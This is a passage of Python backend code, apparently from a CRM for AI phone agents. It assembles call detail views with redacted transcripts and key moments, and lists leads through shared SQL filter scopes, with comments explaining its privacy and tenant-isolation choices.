                "FROM transcript_turns WHERE call_id = :cid ORDER BY idx"
            ),
            {"cid": call_id},
        )
    ).all()
    # A vendor-timed caller line's stored time is when they stopped, not when they began;
    # the timeline says when each answer was heard (`turn_times`).
    lines = [TimedLine(t[0], t[1], t[4], approximate=bool(t[6])) for t in turns]
    times = line_times(lines, stored_timeline(row[41]))
    # From the raw text's length, so the raw and the redacted view flag the same turns. On
    # the stored written times, not the timeline-placed starts: the post-call reading
    # (`pipeline.extractor_transcript`, key moments, `call_mistakes`) decides which lines
    # went unheard before the timeline arrives, so measuring the page from the placed start
    # would flag lines the summary and the details treated as heard, and the reverse.
    unheard = likely_cut_off_rows((t[0], t[1], int(t[7] or 0), t[4]) for t in turns)
    extraction = (
        await session.execute(
            text(
                "SELECT data, valid, moments, needs_review, schema_version, model, unlisted, "
                "errors "
                "FROM call_extractions "
                "WHERE call_id = :cid ORDER BY created_at DESC LIMIT 1"
            ),
            {"cid": call_id},
        )
    ).first()

    signals = (
        (
            await session.execute(
                text(
                    "SELECT kind, occurred_at FROM call_engine_signals "
                    "WHERE engine_call_id = :ecid ORDER BY occurred_at NULLS LAST, created_at"
                ),
                {"ecid": row[32]},
            )
        ).all()
        if row[32]
        else []
    )
    extraction_data: dict[str, Any] = (extraction[0] or {}) if extraction else {}
    captured = await captured_fields(
        session,
        agent_id=row[1],
        schema_version=extraction[4] if extraction else None,
        data=extraction_data,
        unlisted=extraction[6] if extraction else None,
        holder=(await holder_fields(session, [call_id])).get(call_id),
    )
    unclear = unclear_fields(extraction[7] if extraction else None, captured)
    # Only a call that connected names its person from the list: a call nobody answered
    # captured nothing, and listing a name there would read as something said.
    if row[4] == "completed":
        captured = with_known_name(
            captured,
            list_name=row[50],
            lead_name=_caller_name(row[29], agent_name=row[2], business_name=row[43]),
        )
        captured = with_list_columns(
            captured, columns=row[56] if isinstance(row[56], dict) else None
        )
    reading_failed = bool(
        extraction and isinstance(extraction[7], dict) and MODEL_FAILURE in extraction[7]
    )
    progress = await stored_progress(session, call_id)
    quality = (
        await _with_lookups(
            session,
            CallQualityOut.model_validate(row[31]),
            call_id=call_id,
            agent_id=row[1],
            turns=[StoredTurn(t[0], t[1], t[2]) for t in turns],
            unheard=unheard,
        )
        if isinstance(row[31], dict)
        else None
    )
    mistakes, mistakes_script = await _call_mistakes_out(
        session,
        call_id,
        agent_id=row[1],
        campaign_id=row[52],
        inbound_line_id=row[54],
        started_at=row[7],
    )
    return CallDetailOut(
        id=row[0],
        agent_id=row[1],
        agent_name=row[2],
        direction=row[3],
        status=row[4],
        caller_e164=row[5] if row[3] == "inbound" else row[6],
        started_at=row[7],
        duration_s=row[8],
        outcome_tag=normalise_outcome(row[9]),
        sentiment=row[10],
        summary=(
            summary_where(_shown_summary(row[11], row[15]), progress)
            if raw
            else redacted_summary(summary_where(_shown_summary(row[11], row[15]), progress))
        ),
        lead_id=row[12],
        has_recording=bool(row[13]),
        disclosure_played=row[14],
        summary_state=_summary_state(row[11], row[15]),
        headline=row[16],
        test_call=bool(row[17]),
        callback=_callback_out(row[18:23], key=row[44], next_try=row[45]),
        caller_id_hidden=bool(row[33]),
        forwarding_test=bool(row[34]),
        forwarded_to_phone=bool(row[35]),
        business_outcome=row[36],
        business_outcome_label=row[37],
        business_outcome_lead_status=outcome_lead_move(row[40], row[36]),
        not_placed_reason=_not_placed_words(row[38], campaign=bool(row[-1])),
        follow_up_state=row[39],
        summary_local=row[23] if raw else redacted_summary(row[23]),
        summary_language=row[24],
        summary_source=row[25],
        next_step=owner_step(row[26]) if row[26] else None,
        insights=insights_out(row[42]),
        callback_requested=row[27],
        translation_state=row[28],
        lead_name=_caller_name(row[29], agent_name=row[2], business_name=row[43]),
        campaign=_holder_ref(row[52], row[53]),
        inbound_line=_holder_ref(row[54], row[55]),
        language=_call_language(turns, agent_language=row[30]),
        extraction_model=extraction[5] if extraction else None,
        quality=quality,
        timeline=_timeline_out(row[41]) if operator else None,
        ending=await read_ending(session, call_id) if operator else None,
        signals=_signals_out(signals, row[31]),
        transcript=[
            TranscriptTurnOut(
                idx=t[0],
                speaker=t[1],
                text=t[2],
                lang=t[3],
                start_ms=times[t[0]].start_ms,
                play_from_ms=times[t[0]].play_from_ms,
                # Translated from the redacted text, so it is the same on both views.
                text_en=t[5],
                start_approximate=bool(t[6]),
                likely_cut_off=t[0] in unheard,
                redacted=not raw,
            )
            for t in turns
        ],
        extraction=extraction_data,
        captured=captured,
        extraction_valid=not (unclear or reading_failed),
        unclear_fields=unclear,
        next_step_by=next_step_owner(row[46]),
        goal=(
            CallGoalOut(
                goal=str(row[49]),
                reached=goal_verdict(row[48]),
                reason=row[47] if row[48] else None,
            )
            if row[49]
            else None
        ),
        mistakes=mistakes,
        mistakes_shown=get_settings().call_mistakes_shown,
        mistakes_script=mistakes_script,
        steps=[
            CallProgressStepOut(step=s.step, name=s.name, state=s.state, turn_idx=s.turn_idx)
            for s in (progress.steps if progress is not None else ())
        ],
        interest_moments_label=interest_moments_label(
            sells=(await capabilities_for(session, row[51])).sells.applies
        ),
        moments=_key_moments(
            extraction[2] if extraction else None,
            captured=extraction_data.keys(),
            lines=lines,
            times=times,
            raw=raw,
            # The raw words, compared and never returned: a redacted name no longer matches.
            values=extraction_data,
            turn_texts={t[0]: t[8] for t in turns},
            # The core fields only: a business field's marker already carries the label its
            # spec gave it, where the list may fall back to the key for a field no longer
            # in any version.
            labels={field.key: field.label for field in captured if field.core},
            types={field.key: field.type for field in captured},
        ),
        # Per-field "confirm before acting" advisories (P4). NOT on the redaction switch:
        # the reasons are PII-free by construction (the flagged value lives in `extraction`
        # above, this map names only the field and why), so one form serves both the
        # redacted and the raw read.
        extraction_needs_review=(
            extraction[3] if extraction and isinstance(extraction[3], dict) else {}
        ),
    )


def _call_language(turns: Sequence[Any], *, agent_language: str | None) -> str:
    """The call's language tag, by `workers/call_language`'s rule. It reads scripts, not
    words, so the raw and the redacted text give the same answer."""
    return call_language(
        [str(t[2]) for t in turns], agent_language=agent_language or platform_default_language()
    )


def _owner_moment_label(
    item: dict[str, Any], stored: str, labels: Mapping[str, str], types: Mapping[str, str]
) -> str:
    """The sentence the owner reads for a marker (`crm/review_words`), whatever release
    stored it.

    A detail marker is named by the field's label as the details list shows it ("Gave their
    phone type"): the worker writes from the extraction spec, which carries the platform's
    names for the core fields, and markers stored before 2 Dec 2026 read "<label> captured".
    A model suggestion of any other kind reads as its kind's sentence ("Asked to be called
    back"), never the model's own phrasing ("Caller deferred installation steps to later",
    1 Dec 2026), which stays stored and is what `corrected_moment_kind` reads. Labels and
    kinds only, never a value (hard rule 6)."""
    kind = str(item.get("kind") or "")
    if kind == "field_captured":
        key = str(item.get("field") or "")
        return stored_field_said(stored, labels.get(key), types.get(key))
    if item.get("source") == "model" and kind in MOMENT_KINDS:
        return MOMENT_KINDS[kind][1]
    return stored


def _moments_out(
    stored: Any,
    *,
    raw: bool,
    labels: Mapping[str, str] | None = None,
    types: Mapping[str, str] | None = None,
    play_from: Mapping[int, int | None] | None = None,
) -> list[CallMomentOut]:
    """The stored markers, on the SAME redaction switch as the transcript above, each in
    the owner's words (`_owner_moment_label`).

    `raw=False` takes `label_redacted`, `raw=True` takes `label`. A marker's label can
    quote the caller — a model-authored one always does — so it has to move with the rest
    of the screen's text or it becomes the one field that leaks (hard rule 5). The
    endpoint that returns raw already writes an `audit_log` row for the whole read, which
    is what makes one switch sufficient rather than needing a second gate here.

    Unknown or malformed elements are DROPPED rather than raised on. This column is
    written by a worker and read by a request; a marker whose `kind` a later release
    retired must not turn a client's call detail into a 500 on the deploy that removes it.
    Dropping loses one row of a navigation aid, and the transcript beneath is untouched.
    A marker with no words is dropped the same way: the screen would draw it as an empty
    numbered row.
    """
    if not isinstance(stored, list):
        return []
    out: list[CallMomentOut] = []
    for item in stored:
        if not isinstance(item, dict):
            continue
        label = _label_for(item, raw=raw)
        if label is None or not label.strip():
            continue
        label = " ".join(label.split())
        try:
            kind = item["kind"]
            if item.get("source") == "model":
                # A stored suggestion whose own label contradicts its kind (a call back filed
                # as a buying signal) is read as its label says, so past calls read right.
                corrected = corrected_moment_kind(kind, label)
                if corrected is None:
                    continue
                if corrected != kind:
                    kind, item = corrected, {**item, "category": None}
            label = _owner_moment_label({**item, "kind": kind}, label, labels or {}, types or {})
            turn_idx = item.get("turn_idx")
            importance = item.get("importance")
            # A stored `at_ms` on a caller line is when the vendor wrote the line, after the
            # caller stopped; the line's play-from point is where the transcript seeks to.
            line_play = play_from.get(turn_idx) if play_from and isinstance(turn_idx, int) else None
            out.append(
                CallMomentOut(
                    at_ms=line_play if line_play is not None else item["at_ms"],
                    turn_idx=int(turn_idx) if isinstance(turn_idx, int) else None,
                    kind=kind,
                    # Rows written before categories existed carry none; the kind decides.
                    category=item.get("category") or MOMENT_KINDS[kind][0],
                    label=label,
                    source=item["source"],
                    # Rows written before `precision` existed came from exact offsets only:
                    # an approximate turn time could not anchor a marker then.
                    precision=item.get("precision") or "exact",
                    importance=int(importance) if isinstance(importance, int) else 2,
                )
            )
        except (KeyError, TypeError, ValueError, ValidationError):
            continue
    return sorted(out, key=lambda m: (m.at_ms or 0, m.turn_idx or 0))


async def _call_moments(
    session: AsyncSession, call_ids: set[UUID]
) -> dict[UUID, list[CallMomentOut]]:
    """Each call's key moments, REDACTED, in one query: the lead page's per-call list.

    Always the redacted view: the lead page has no audited raw read, so a model label
    (which can quote the caller) shows its redacted form, exactly as the call page does
    by default (hard rule 5). RLS scopes the read to the tenant.
    """
    if not call_ids:
        return {}
    rows = (await session.execute(text(_LEAD_CALL_MOMENTS_SQL), {"ids": list(call_ids)})).all()
    # The core fields' names as the account's details lists show them; a business field's
    # marker already carries its own label.
    core = core_fields(await core_labels(session))
    labels = {field.key: field.label for field in core}
    types = {field.key: field.type for field in core}
    out: dict[UUID, list[CallMomentOut]] = {}
    for row in rows:
        lines = [
            TimedLine(int(t["idx"]), str(t["speaker"]), t["start_ms"], bool(t["approximate"]))
            for t in row[3] or []
        ]
        out[row[0]] = _key_moments(
            row[1],
            captured=(row[2] or {}).keys(),
            lines=lines,
            times=line_times(lines, stored_timeline(row[4])),
            raw=False,
            labels=labels,
            types=types,
            values=row[2] or {},
            turn_texts={int(t["idx"]): str(t.get("text") or "") for t in row[3] or []},
        )
    return out


#: Each call's latest reading (the one the call page shows), when it has markers, with the
#: call's lines and its timeline, so the lead page times and filters a marker exactly as the
#: call page does. A line's raw words are only compared against a quoted value, never
#: returned.
_LEAD_CALL_MOMENTS_SQL = (
    "SELECT r.call_id, r.moments, r.data, "
    "(SELECT jsonb_agg(jsonb_build_object('idx', t.idx, 'speaker', t.speaker, "
    "'start_ms', t.start_ms, 'approximate', t.start_approximate, 'text', t.text) "
    "ORDER BY t.idx) "
    "FROM transcript_turns t WHERE t.call_id = r.call_id), c.engine_timeline "
    "FROM (SELECT DISTINCT ON (call_id) call_id, moments, data FROM call_extractions "
    "WHERE call_id = ANY(:ids) ORDER BY call_id, created_at DESC) r "
    "JOIN calls c ON c.id = r.call_id WHERE r.moments IS NOT NULL"
)


def _key_moments(
    stored: Any,
    *,
    captured: Collection[str],
    lines: Sequence[TimedLine],
    times: Mapping[int, LineTime],
    raw: bool,
    labels: Mapping[str, str],
    types: Mapping[str, str] | None = None,
    values: Mapping[str, Any] | None = None,
    turn_texts: Mapping[int, str] | None = None,
) -> list[CallMomentOut]:
    """A call's key moments as the call page and the lead page both show them: a captured
    marker only where the reading backs it on a caller line, and a quoted value only on a
    line that says it (`field_backed`), each timed from where its line plays
    (`turn_times`)."""
    return _moments_out(
        field_backed(
            stored,
            captured=captured,
            caller_turns={line.idx for line in lines if line.speaker == "caller"},
            values=values,
            turn_texts=turn_texts,
        ),
        raw=raw,
        labels=labels,
        types=types,
        play_from={idx: t.play_from_ms for idx, t in times.items()},
    )


def _label_for(item: dict[str, Any], *, raw: bool) -> str | None:
    """Which of a stored marker's two labels this view may show, or None to drop it.

    The raw view takes `label`. The redacted view takes `label_redacted` — and when that
    key is ABSENT the answer depends on who wrote the marker, which is the only place in
    this file where `source` changes behaviour rather than presentation:

    * a `derived` label is generated from the field's own name and provably carries no
      caller data (`workers/moments._moment` sets both keys to one string), so falling
      back to `label` shows the right text and keeps the marker;
    * a `model` label quotes the caller. Falling back there would print raw text in the
      view whose entire promise is that it does not (hard rule 5), so the marker is
      dropped instead.

    The alternative — trusting that the writer always sets both — is the assumption every
    redaction defect in this repo has been made of. A row can also arrive from a restore,
    a hand-fix, or a release that changed the shape.
    """
    if raw:
        value = item.get("label")
        return str(value) if value is not None else None
    redacted = item.get("label_redacted")
    if redacted is not None:
        return str(redacted)
    if item.get("source") == "derived":
        fallback = item.get("label")
        return str(fallback) if fallback is not None else None
    return None


class RecordingRef(NamedTuple):
    """Where OUR copy of a call's audio is, and how long it plays for.

    The duration travels WITH the key because the caller needs both to mint a link that
    outlives the audio, and reading them in two queries would let a retention sweep
    delete the row between them — answering with a key whose duration is a guess.
    """

    key: str
    duration_s: int | None


async def recording_ref_for(session: AsyncSession, call_id: UUID) -> RecordingRef:
    """The object key for this call's recording, or a 404 that says WHICH thing is absent.

    Two different 404s on purpose (the D-65 discriminator applied to a read): a call id
    that names nothing is "Call", and a real call that was never recorded — or whose
    audio a retention sweep has already destroyed — is "Recording". An owner who mistyped
    a URL and an owner whose 90 days elapsed need different next actions.
    """
    row = (
        await session.execute(
            text("SELECT recording_url, duration_s FROM calls WHERE id = :cid"),
            {"cid": call_id},
        )
    ).first()
    if row is None:
        raise ProblemError.not_found("Call")
    if not row[0]:
        raise ProblemError.not_found("Recording")
    return RecordingRef(key=str(row[0]), duration_s=int(row[1]) if row[1] is not None else None)


# --- leads --------------------------------------------------------------------


# What it notes, then what it stopped noting (`campaigns/notes.retired_after`): its earlier
# leads keep those values, so the columns keep them too.
_CAMPAIGN_FIELDS_SQL = "SELECT extraction_fields || retired_fields FROM campaigns WHERE id = :cid"


async def lead_columns(
    session: AsyncSession, agent_id: UUID | None = None, *, campaign_id: UUID | None = None
) -> list[ExtractionField]:
    """The Leads table columns are what the calls note (TRD §7, D-1028): one campaign's
    leads (`campaign_id`) take that campaign's list; otherwise every detail the account's
    campaigns and lines note, narrowed by `agent_id` to the jobs in that agent's voice.
    Archived jobs count too: archiving keeps a campaign's leads, so it keeps their columns.

    The core every lead carries comes first (`whyb_shared.lead_fields`); its `name` is
    the fixed Name column, which `crm/columns.available` keeps in its own place."""
    if campaign_id:
        own = (await session.execute(text(_CAMPAIGN_FIELDS_SQL), {"cid": campaign_id})).scalar()
        return with_core(own or [], await core_labels(session))
    return with_core(
        await account_fields(session, agent_id=agent_id, archived=True),
        await core_labels(session),
    )


# The lead row's columns, in `_lead_out`'s order, and the join that names its owner.
#
# `memberships` carries the join rather than `users` directly: `users` is a GLOBAL table
# with no RLS (DATA-MODEL §2 — identity crosses tenants), so
# `JOIN users ON users.id = l.assigned_to` would happily print a stranger's name.
# `memberships` is FORCE-RLS'd, so a person this tenant may not see resolves to NULL and
# `LeadOut.assigned_to_name` says so.
#
# **`m.tenant_id = l.tenant_id` IS THE SECOND HALF, and this comment used to assert the
# first half was all of it.** It said `memberships` is "force-RLS'd on `tenant_id`", full
# stop. That is not what the policy says: migration `8c31d0f4ab27` widened it to
# `tenant_id = app.tenant_id OR user_id = app.user_id`, deliberately, so that a session can
# answer "which tenants may I enter" before it has a tenant. Under that second arm the
# requesting user's own membership rows in EVERY tenant they belong to are visible, and a
# `LEFT JOIN` with no tenant predicate multiplies against them — one lead assigned to the
# person reading the page would come back once per account that person holds, spending the
# page's `LIMIT` on duplicates and writing the same contact into `export.csv` that many
# times.
#
# **THAT IS NOT REACHABLE TODAY, and the reason is a fact about a DIFFERENT module.**
# `app.user_id` is set in exactly one place — `db.session.user_session`, the pre-tenant
# identity lookup — and never inside `tenant_session`, so the second arm evaluates against
# NULL and is inert on every request that reaches this SQL (verified: `app.user_id` has one
# writer in the tree). The predicate is here because that is a property of the session
# plumbing, not of this query, and it is the sort of fact a future `tenant_session` that
# carries the caller's identity would silently take away.
# `tests/lead_owner_join_tenancy_test.py` sets the GUC by hand to hold the join to it
# either way.
#
# Spelled `m.tenant_id = l.tenant_id` rather than against the GUC because it states that
# these two rows belong together, which is true whatever the session is scoped to.

_LEAD_COLUMNS = (
    "l.id, l.phone_e164, l.name, l.status, l.source, l.data, l.schema_version, "
    "l.call_count, l.is_repeat_caller, l.first_call_id, l.last_call_id, "
    "l.created_at, l.updated_at, "
    "l.assigned_to, owner.name AS assigned_to_name, "
    # What the last call came to and what is next (F-7), read through the last call and the
    # lead's live call backs rather than copied onto the lead, so they cannot drift. Scalar
    # subqueries, not joins: a join here would bring a second `status` and `id` into scope
    # for every filter written against this projection. Both are index reads
    # (`calls_pkey`, `ix_scheduled_callbacks_lead_live`) on a page of at most 200 rows.
    "l.status_set_by, "
    "(SELECT lc.headline FROM calls lc WHERE lc.id = l.last_call_id) AS last_call_headline, "
    "(SELECT lc.outcome_tag FROM calls lc WHERE lc.id = l.last_call_id) AS last_call_outcome, "
    "(SELECT lc.next_step FROM calls lc WHERE lc.id = l.last_call_id) AS next_step, "
    "(SELECT min(sc.requested_at) FROM scheduled_callbacks sc WHERE sc.lead_id = l.id "
    " AND sc.tenant_id = l.tenant_id AND sc.status IN ('scheduled', 'dialing')) "
    "AS next_callback_at, "
    "(SELECT lc.business_outcome_label FROM calls lc WHERE lc.id = l.last_call_id) "
    "AS last_call_business_outcome_label, "
    "(SELECT COALESCE(lc.started_at, lc.created_at) FROM calls lc WHERE lc.id = l.last_call_id) "
    "AS last_call_at"
)
_LEAD_OWNER_JOIN = (
    "LEFT JOIN memberships m ON m.user_id = l.assigned_to AND m.tenant_id = l.tenant_id "
    "LEFT JOIN users owner ON owner.id = m.user_id"
)


def _lead_scope(
    params: dict[str, Any],
    *,
    search: str | None,
    agent_id: UUID | None,
    assigned_to: UUID | None = None,
    field_filters: FieldFilters | None = None,
    skip_field: str | None = None,
    more: LeadRowFilters | None = None,
) -> list[str]:
    """The filters that define WHICH leads a request is about, minus `status`.

    Shared by the list, its per-status counts and the CSV export, so that "export what
    I am looking at" is a property of one function rather than a coincidence between
    three copies of a WHERE clause. `status` is deliberately not here: the counts need
    the scope WITHOUT it (see `list_leads_page`).

    Every clause is qualified `l.`, and every caller therefore says `FROM leads l`. That
    is not decoration: the row query joins `users` to name the owner, and `users.name`
    and `leads.name` would otherwise make the search clause an ambiguous-column error.

    `agent_id` filters ROWS. It used to select only the extraction schema that supplies
    the table's COLUMNS while every agent's rows came back, so a two-agent tenant read
    agent B's leads under agent A's capture list — and the export's own too-large
    remediation ("Export one agent at a time with ?agent_id=") could never relieve the
    cap it advertised. `leads.agent_id` is NOT NULL and part of
    UNIQUE(tenant_id, phone_e164, agent_id), so a lead belongs to exactly one agent and
    "rows for this agent" is well defined (DATA-MODEL §5).

    `assigned_to` is the "my leads" filter and lives HERE for the reason the paragraph
    above records about `agent_id`: a filter the screen applies and the export ignores
    is how somebody narrows the table to their own twenty leads, presses Export and
    mails a supplier the whole contact list. It is a real predicate on a real column —
    never a slice of the page — and migration d2b6f04a17c9 measured the partial index
    that keeps it off a sequential scan.

    `field_filters` are the FACETS, and they are the same kind of predicate for the same
    reason: they narrow the table, so they must narrow the file. Each entry is one
    extraction-schema key and the values selected under it, and the shape follows the
    researched standard — OR within a facet (`= ANY`), AND across facets (one clause
    each). Keys reach here already checked against the agent's extraction schema by the
    route; they are still bound parameters rather than interpolated, because "validated
    upstream" is a fact about today's caller.

    `skip_field` omits ONE facet's own clause, which is what makes a facet count
    answerable: "how many rows would this value give me" is a question about the table
    with every OTHER filter applied. It is the same decision `status_counts` already
    makes about `status`, spelled the same way.
    """
    clauses = ["l.deleted_at IS NULL"]
    if search:
        # Name or phone suffix. Never a LIKE on the full number in a logged query
        # string — the route passes this as a bound parameter for that reason.
        clauses.append("(l.name ILIKE :search OR l.phone_e164 LIKE :phone_suffix)")
        params["search"] = contains_pattern(search)
        params["phone_suffix"] = phone_suffix_pattern(search)
    if agent_id:
        clauses.append("l.agent_id = :agent_id")
        params["agent_id"] = agent_id
    if assigned_to:
        clauses.append("l.assigned_to = :assigned_to")
        params["assigned_to"] = assigned_to
    for i, (key, values) in enumerate(sorted((field_filters or {}).items())):
        if key == skip_field or not values:
            continue
        # `->>` yields text, so every comparison is a text comparison and a number field
        # matches on its rendered form. Facets are enum fields (crm.columns.facetable),
        # where the stored value IS the declared string, so this is exact rather than
        # lucky — a numeric facet would need a cast and there is deliberately no such
        # thing yet.
        clauses.append(f"l.data ->> :ff_k{i} = ANY(:ff_v{i})")
        params[f"ff_k{i}"] = key
        params[f"ff_v{i}"] = list(values)
    if more is not None:
        # D-893's dates, latest-call, call-back, follow-up and captured-text predicates.
        clauses += lead_row_clauses(more, params)
    return clauses


@dataclass(frozen=True, slots=True)
class LeadPage:
    """One page of leads, plus the two numbers that describe what it is a page OF."""

    items: list[LeadOut]
    # Rows matching EVERY filter, `status` included — what "showing 50 of 140" counts.
    total: int
    # status → count across ALL six statuses, for the same search/agent scope. Never
    # narrowed by `status`, which is the whole reason it exists.
    status_counts: dict[str, int]


async def list_leads_page(
    session: AsyncSession,
    *,
    limit: int = 50,
    offset: int = 0,
    status: str | None = None,
    search: str | None = None,
    agent_id: UUID | None = None,
    assigned_to: UUID | None = None,
    field_filters: FieldFilters | None = None,
    more: LeadRowFilters | None = None,
) -> LeadPage:
    """A page of leads and a truthful per-status breakdown of the set it came from.

    **Two queries, same as before.** The `SELECT count(*)` that produced `total` is now
    a `GROUP BY status` over the scope MINUS the status filter, and `total` is read back
    out of that map (or is its sum when no status is asked for). Same single pass over
    the same rows, a hash aggregate over at most six groups on top, and no second trip:
    the per-status counts are effectively free relative to the count we already paid
    for. Costing them as a separate query would have doubled the scan on every keystroke
    of the debounced search, which is the version of this that was not worth shipping.

    The counts follow the SEARCH (and the agent scope) and ignore the STATUS filter.
    That is the only combination that answers the question the UI is asking — "of what
    I am looking at, how much sits in each stage" — and it is also the cheap one: a
    whole-account breakdown next to a searched page would need its own unfiltered scan.
    The response field is named `status_counts_matching_search` so a reader never has to
    come here to find out which it is.
    """
    params: dict[str, Any] = {"limit": min(limit, MAX_PAGE), "offset": offset}
    scope = _lead_scope(
        params,
        search=search,
        agent_id=agent_id,
        assigned_to=assigned_to,
        field_filters=field_filters,
        more=more,
    )
    scope_where = f"WHERE {' AND '.join(scope)}"

    grouped = (
        await session.execute(
            text(f"SELECT l.status, count(*) FROM leads l {scope_where} GROUP BY l.status"), params
        )
    ).all()
    # Zero-fill: a status the tenant has none of must answer 0, not go missing. The UI
    # renders one badge per status, and an absent key there is indistinguishable from a
    # field the server failed to send.
    counts = dict.fromkeys(LEAD_STATUSES, 0)
    for name, count in grouped:
        counts[str(name)] = int(count)
    # A status outside the enum matches no rows, which is exactly what `.get(..., 0)`
    # says — and the row query below independently agrees by returning nothing.
    total = counts.get(status, 0) if status else sum(counts.values())

    row_clauses = list(scope)
    if status:
        row_clauses.append("l.status = :status")
        params["status"] = status
    rows = (
        await session.execute(
            text(
                f"SELECT {_LEAD_COLUMNS} "
                f"FROM leads l {_LEAD_OWNER_JOIN} WHERE {' AND '.join(row_clauses)} "
                # `id DESC` is not decoration. OFFSET pagination is only correct over a
                # TOTAL order, and `updated_at` is not one: leads written by a single
                # import share it to the microsecond, and Postgres is free to order ties
                # differently per query — so a row lands on two pages while another
                # lands on none, with `total` staying right throughout. Offset itself is
                # kept deliberately (see the note in `list_leads`).
                # Qualified `l.`, like every other column here: `memberships` and `users`
                # both carry an `id` and an `updated_at`, so the owner join turns a bare
                # ORDER BY into an ambiguous-column error rather than a wrong sort.
                "ORDER BY l.updated_at DESC, l.id DESC LIMIT :limit OFFSET :offset"
            ),
            params,
        )
    ).all()
    return LeadPage(items=[_lead_out(r) for r in rows], total=total, status_counts=counts)


#: How many groups `lead_groups` returns; its `total` still counts every lead in scope.
MAX_LEAD_GROUPS: Final = 12

LeadGroupBy = Literal["source", "agent"]
_LEAD_GROUP_KEY: Final[dict[LeadGroupBy, str]] = {
    "source": "l.source",
    "agent": "l.agent_id::text",
}


@dataclass(frozen=True, slots=True)
class LeadGroups:
    """Leads counted per source or per agent over one lens scope, largest first.

    `groups` holds at most `MAX_LEAD_GROUPS` (key, label, count); `total` and
    `groups_total` count every lead and every group in scope, so a chart can say "top N of
    M" rather than presenting the cut as the whole."""

    groups: list[tuple[str, str | None, int]]
    total: int
    groups_total: int


async def lead_groups(
    session: AsyncSession,
    *,
    by: LeadGroupBy,
    status: str | None = None,
    search: str | None = None,
    agent_id: UUID | None = None,
    assigned_to: UUID | None = None,
    field_filters: FieldFilters | None = None,
    more: LeadRowFilters | None = None,
) -> LeadGroups:
    """Leads per source or per agent, over the same `_lead_scope` the table and its
    status counts use, so a chart and the Leads screen under the same lens agree."""
    params: dict[str, Any] = {"limit": MAX_LEAD_GROUPS}
    clauses = _lead_scope(
        params,
        search=search,
        agent_id=agent_id,
        assigned_to=assigned_to,
        field_filters=field_filters,
        more=more,
    )
    if status:
        clauses.append("l.status = :status")
        params["status"] = status
    key = _LEAD_GROUP_KEY[by]
    rows = (
        await session.execute(
            text(
                "WITH counted AS MATERIALIZED ("
                f"  SELECT {key} AS k, count(*) AS n FROM leads l "
                f"  WHERE {' AND '.join(clauses)} GROUP BY 1"
                ") "
                "SELECT k, n, sum(n) OVER () AS total, count(*) OVER () AS groups "
                "FROM counted ORDER BY n DESC, k ASC LIMIT :limit"
            ),
            params,
        )
    ).all()
    labels: dict[str, str] = {}
    if by == "agent" and rows:
        named = await session.execute(
            text("SELECT id::text, name FROM agents WHERE id = ANY(CAST(:ids AS uuid[]))"),
            {"ids": [str(r.k) for r in rows]},
        )
        labels = {str(r[0]): str(r[1]) for r in named.all()}
    return LeadGroups(
        groups=[
            (str(r.k), labels.get(str(r.k)) if by == "agent" else str(r.k), int(r.n)) for r in rows
        ],
        total=int(rows[0].total) if rows else 0,
        groups_total=int(rows[0].groups) if rows else 0,
    )


async def lead_ids_matching(
    session: AsyncSession,
    *,
    status: str | None = None,
    search: str | None = None,
    agent_id: UUID | None = None,
    assigned_to: UUID | None = None,
    field_filters: FieldFilters | None = None,
    more: LeadRowFilters | None = None,
) -> list[UUID]:
    """Every lead the lens matches, newest first, with no cap: what a plan freezes
    (`crm/lens.lead_ids`, D-893). The same `_lead_scope` as the table and the export."""
    params: dict[str, Any] = {}
    clauses = _lead_scope(
        params,
        search=search,
        agent_id=agent_id,
        assigned_to=assigned_to,
        field_filters=field_filters,
        more=more,
    )
    if status:
        clauses.append("l.status = :status")
        params["status"] = status
    rows = await session.execute(
        text(
            f"SELECT l.id FROM leads l WHERE {' AND '.join(clauses)} "
            "ORDER BY l.created_at DESC, l.id DESC"
        ),
        params,
    )
    return [UUID(str(row[0])) for row in rows.all()]


async def leads_ranked_by_id(
    session: AsyncSession,
    *,
    lead_ids: Sequence[UUID],
    status: str | None = None,
    search: str | None = None,
    agent_id: UUID | None = None,
    assigned_to: UUID | None = None,
    field_filters: FieldFilters | None = None,
    more: LeadRowFilters | None = None,
) -> list[LeadOut]:
    """These leads, in the order they were given, with the Leads screen's filters applied.

    THE HYDRATION HALF OF SEMANTIC SEARCH (`crm/lead_search.py`). The ranking comes from
    the caller-chunk store, which knows about vectors and nothing about a client's screen;
    this turns a ranked list of ids back into rows.

    **`_lead_scope` IS REUSED RATHER THAN RE-STATED, and that is the whole design.** Every
    filter the list, the facet counts and the CSV export honour is honoured here by
    construction — a semantic search inside "hot leads assigned to me" is those leads
    ranked, not a second definition of what the set is. A filter added to that function
    reaches this surface with no change here, which is the property the alternative (a
    hand-written WHERE clause for search) would have quietly lost.

    ORDER IS THE CALLER'S, restored by `array_position` over the ids: an RRF score is not a
    column of `leads` and re-sorting by `updated_at` would throw the ranking away. A lead
    the filters excluded is simply absent, which is why the caller ranks deeper than it
    displays and reports what it actually got rather than promising `k` rows.
    """
    if not lead_ids:
        return []
    params: dict[str, Any] = {"ids": list(lead_ids)}
    clauses = _lead_scope(
        params,
        search=search,
        agent_id=agent_id,
        assigned_to=assigned_to,
        field_filters=field_filters,
        more=more,
    )
    clauses.append("l.id = ANY(:ids)")
    if status:
        clauses.append("l.status = :status")
        params["status"] = status
    rows = (
        await session.execute(
            text(
                f"SELECT {_LEAD_COLUMNS} FROM leads l {_LEAD_OWNER_JOIN} "
                f"WHERE {' AND '.join(clauses)} "
                # `array_position` and not a CASE ladder: the ids arrive as a bound array
                # and their POSITION in it is the rank, so the ordering needs no value
                # spliced into the statement (hard rule 1's neighbour, D-172).
                "ORDER BY array_position(CAST(:ids AS uuid[]), l.id)"
            ),
            params,
        )
    ).all()
    return [_lead_out(r) for r in rows]


@dataclass(frozen=True, slots=True)
class FacetValue:
    """One selectable value of one facet, and how many rows it would give you."""

    value: str
    count: int
    #: Is this value in the extraction schema's `enum_values`? A `False` here is a value
    #: the client's DATA contains and their capture list no longer declares — a schema
    #: edited after rows were captured. It is offered anyway, because a value that
    #: demonstrably exists and cannot be filtered on is a table that lies about itself,
    #: and it is flagged so the UI can say which of the two it is.
    declared: bool


@dataclass(frozen=True, slots=True)
class Facet:
    """One extraction-schema enum field, rendered as a filter group."""

    key: str
    label: str
    values: tuple[FacetValue, ...]


@dataclass(frozen=True, slots=True)
class FacetSet:
    facets: tuple[Facet, ...]
    #: Enum fields beyond `MAX_FACET_FIELDS`. Reported rather than hidden — a client
    #: whose ninth facet is missing should be told, not left to wonder.
    omitted_field_count: int


async def lead_facets(
    session: AsyncSession,
    *,
    fields: list[ExtractionField],
    agent_id: UUID | None = None,
    status: str | None = None,
    search: str | None = None,
